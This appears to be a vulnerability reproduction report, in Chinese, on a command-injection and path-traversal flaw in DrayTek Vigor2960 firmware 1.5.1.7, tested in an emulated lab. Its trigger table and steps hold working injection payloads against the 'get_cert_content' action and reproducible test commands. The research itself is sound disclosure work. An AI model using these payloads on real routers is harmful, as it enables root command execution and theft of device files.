# VULN-certcontent-lowpriv —— DrayTek Vigor2960 1.5.1.7 level-1（user）会话可用 `get_cert_content` 注入命令并任意读文件（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=get_cert_content`（handler vaddr 0x24ee4）
- 触发机理：
  - 会话门是 **level > 0**：0x24efc `bl 0x1e0d4`；0x24f00 `subs r3, r0, #0`；0x24f14 `bgt` → 任意 level-1 会话通过（匿名请求得到 `status -10`）
  - `name` 过 0xac80 清洗（去 `; % \` | > ' " $` TAB LF CR，**保留 `/`、`#`、`&`、`<`、空格**）后被**不加引号**地放进 popen 模板 `cat /etc/ipsec.d/cacerts/%s.crt | grep "BEGIN CERTIFICATE" -A 50`（及 `certs/%s.pem`、`certs/%s.crt`），子进程 stdout 直接作为 HTTP 响应正文（0x16e64 popen）
  - 因此 `name=x&id&` → `&` 追加命令并回显；`name=x&echo <nonce>&` 回显指定字符串；`name=../../config/admin2fa #`（`#` 注释掉后缀）→ `cat` 读出配置文件
- 可观察现象（level-1 会话）：
  - 认证：login `rv4user`（主组 `user`，gid 502）→ 正文 `user`，`/fw/tmp/session.json` 里 `level` = **1**
  - 对照（无会话）：`get_cert_content&name=x&id&` → HTTP 200 `{"response": {"status": -10, ...}}`
  - 对照（良性名）：`name=nosuch` → HTTP 200 **空正文**，无命令输出
  - 对照（权限门）：同 level-1 会话发 `set_table` → `status 1`
  - 触发 1：`name=x&id&` → HTTP 200 正文 `uid=0(root) gid=0(root)`（23 字节）
  - 触发 2：`name=x&echo <nonce>&` → HTTP 200 正文恰为本次 `REPRO_NONCE`
  - 触发 3（路径穿越）：`name=../../config/admin2fa #` → HTTP 200 正文 378 字节，与容器内 `/etc/persistence/config/admin2fa` 逐字节相同
- 证据（本目录）：
  - `evidence/VULN-certcontent-lowpriv.pcap` —— 108 帧真实 dumpcap 抓包（sha256 `47f325ede0060cd8ab1344a0e0036eb762cad61fabbc91a1c73d638bff563882`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-certcontent-lowpriv.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**一个 level-1（主组 `user`，gid 502）本地账号**；出厂快照只有 `admin`（gid 500），PoC 用 `docker exec` 对 `/fw/etc/persistence/data/passwd` 追加/替换 `rv4user`（uid 601、gid 502，口令哈希 `openssl passwd -1` 现算）——等价于管理员创建的 appuser/sysuser 账号
- 需要 `docker exec` 读 `session.json`（只读 `username`/`level`，不输出 session key）并比对容器内 `admin2fa` 文件内容
- 路径穿越读到的文件仅 `/etc/persistence/config/admin2fa`（378 字节，2FA 配置，不含口令明文）；未读其它文件
- 明确规定不覆盖：真机；`certs/%s.pem`、`certs/%s.crt` 另两个模板（同一拼接方式，静态同理）；未尝试用其它名字越权读取证书目录之外更多文件；未做写文件/RCE 持久化

## 3. 复现环境

- 固件：`Vigor2960 1.5.1.7`（revision 8229）UBIFS rootfs 解包到镜像 `/fw`；ARM 32-bit EABI4 LSB（glibc 2.7）
- 容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `mainfunction.cgi`）；`/etc/config` → `/etc/persistence/config`、`/etc/passwd` → `/etc/persistence/data/passwd`；会话表 `/var/session.json`（`/fw/tmp/session.json`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`（**本次验证实例**：容器 `vigor2960-rv4`、端口 `18124`、filter `tcp port 18124`）；验证完 `docker rm -f`

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
timeout 90 bash -c 'until curl -s --noproxy "*" -o /dev/null -w "%{http_code}" \
  http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done'
cd "$PROJ"
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
  poc/vuln-certcontent-lowpriv.py --target http://127.0.0.1:18096 \
  --cve VULN-certcontent-lowpriv --project "$PROJ" \
  --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

PoC 单独试跑：`REPRO_NONCE=RV-xxx VIGOR_CONTAINER=vigor2960-1517 python3 poc/vuln-certcontent-lowpriv.py --target http://127.0.0.1:18096`（PoC 自己建账号，幂等）。

本次生成该 PCAP 的实例：容器 `vigor2960-rv4`、端口 `18124`、filter `tcp port 18124`（`evidence/MAP.tsv` 可查）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-certcontent-lowpriv.pcap`，108 帧，sha256 `47f325ede0060cd8ab1344a0e0036eb762cad61fabbc91a1c73d638bff563882`
- 本次运行 nonce：`RV-6ca1bfbe197900399dbd1831`（见 `MANIFEST.json`；PCAP 原始字节可检索），`verified_at` `2026-12-22T04:16:07Z`
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18124`，started_at=`2026-12-22T04:12:17Z`，stopped_at=`2026-12-22T04:12:22Z`，tag=`rv-VULN-certcontent-lowpriv-1797912737-2532477`
- 逐流摘要（共 8 个 POST / 8 个响应；全部请求带 `X-Repro-Nonce` 头）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`，解码后） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code` | 12 | 200 `disable` |
| 22 | `action=login`（base64 用户名 `rv4user` / 口令） | 26 | 200 `user` + `Set-Cookie: SESSION_ID_VIGOR` |
| 36 | `get_cert_content&name=x&id&&type=trustca&status=x`，**无**会话（上下文） | 38 | 200 `status -10` |
| 48 | `get_cert_content&name=nosuch&type=trustca&status=x`（良性对照） | 50 | 200 空正文（0 字节） |
| 60 | `action=set_table`（level-1 会话，权限门对照） | 66 | 200 `status 1` |
| 76 | `get_cert_content&name=x&id&&type=trustca&status=x`，level-1 会话（**触发 1**） | 78 | 200 正文 `uid=0(root) gid=0(root)`（23 字节） |
| 88 | `get_cert_content&name=x&echo RV-6ca1bfbe197900399dbd1831&&type=trustca&status=x`（**触发 2**） | 90 | 200 正文 `RV-6ca1bfbe197900399dbd1831`（27 字节） |
| 100 | `get_cert_content&name=../../config/admin2fa #&type=trustca&status=x`（**触发 3，路径穿越**） | 104 | 200 正文 378 字节 = `admin2fa` 文件内容 |

### 5.2 关键响应 / 容器观测

- `session.json`：`rv4user` 的 session `level=1`（PoC 只打印 level）
- 帧 76→78 正文 `uid=0(root) gid=0(root)` —— `id` 输出，不是脚本文本
- 帧 88→90 正文恰为本次 nonce `RV-6ca1bfbe197900399dbd1831`，证明命令在**本次**运行里执行
- 帧 100→104 正文 378 字节，与 `docker exec <容器> cat /fw/etc/persistence/config/admin2fa` 的 378 字节逐字节一致（首行 `config 'adminprofile' 'admin'`）
- 帧 48→50 良性名正文 0 字节；帧 36→38 无会话 `status -10`；帧 60→66 同会话 `set_table` `status 1`
- 每次请求都带 `X-Repro-Nonce: RV-6ca1bfbe197900399dbd1831`

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | login `rv4user` | 正文 `user`，session level=1 | 200 `user`，level 1 |
| 上下文 | 触发请求无 Cookie | `status -10` | 200 `status -10` |
| 对照（良性） | `name=nosuch` | 空正文，无命令输出 | 200，0 字节 |
| 对照（门限） | level-1 会话发 set_table | `status 1` | 200 `status 1` |
| 触发 1 | `name=x&id&` | 正文含 `uid=0(root)` | 200，`uid=0(root) gid=0(root)` |
| 触发 2 | `name=x&echo <nonce>&` | 正文=本次 nonce | 200，`RV-6ca1bfbe197900399dbd1831` |
| 触发 3 | `name=../../config/admin2fa #` | 读到 378 字节配置文件 | 200，378 字节，与容器文件一致 |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证 WAN 侧暴露
- level-1 账号是 PoC 通过 `docker exec` 写入本地 passwd 的模拟（出厂无 low-priv 账号）；真机上需管理员先建号
- 只读了 `/etc/persistence/config/admin2fa` 一个文件做穿越证明；未穷举可读文件（如证书、密钥、passwd），只用 `id` 证明命令执行
- 同一 sink 的 `certs/%s.pem`、`certs/%s.crt` 两个模板未动态触发（拼接方式相同）；`echo`/`id` 之外的写文件命令未测
- 观察到的仿真噪声：在 qemu-user 负载下，该 CGI 偶尔返回 lighttpd 的通用 `500 - Internal Server Error` 页面（369 字节，日志无 `uncaught target signal 11` 记录），PoC 对良性对照做了最多 3 次重试；本次记录的这次运行里没有出现
- PCAP 里可见本 PoC 自建 lab 账号 `rv4user` 的 base64 用户名与口令（仅本地仿真测试凭据；报告不写会话 Cookie 值）
- hunt 阶段证据在 `../draytek_vigor2960_1.5.1.7_hunt11/hunt/findings/VULN-certcontent-lowpriv.md`，与本复现交付独立；更早的 admin 前提报告见 round-2 `VULN-cert-content-injection`

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` `get_cert_content` 0x24ee4（门 0x24efc/0x24f00/0x24f14、`cgiGetValue("name")` 0x24f28、0xac80 清洗 0x24f2c、popen 模板 `cat /etc/ipsec.d/cacerts/%s.crt` / `certs/%s.pem` / `certs/%s.crt`、调用 0x16e64）；门 0x1e0d4；`/fw/etc/persistence/data/{passwd,group}`
- 关联：`VULN-cmdtbl-lowpriv-direct`、`VULN-operator-l4-settable-eval`、`VULN-modifyrow-lowpriv`
- CWE-78 / CWE-22（路径穿越）
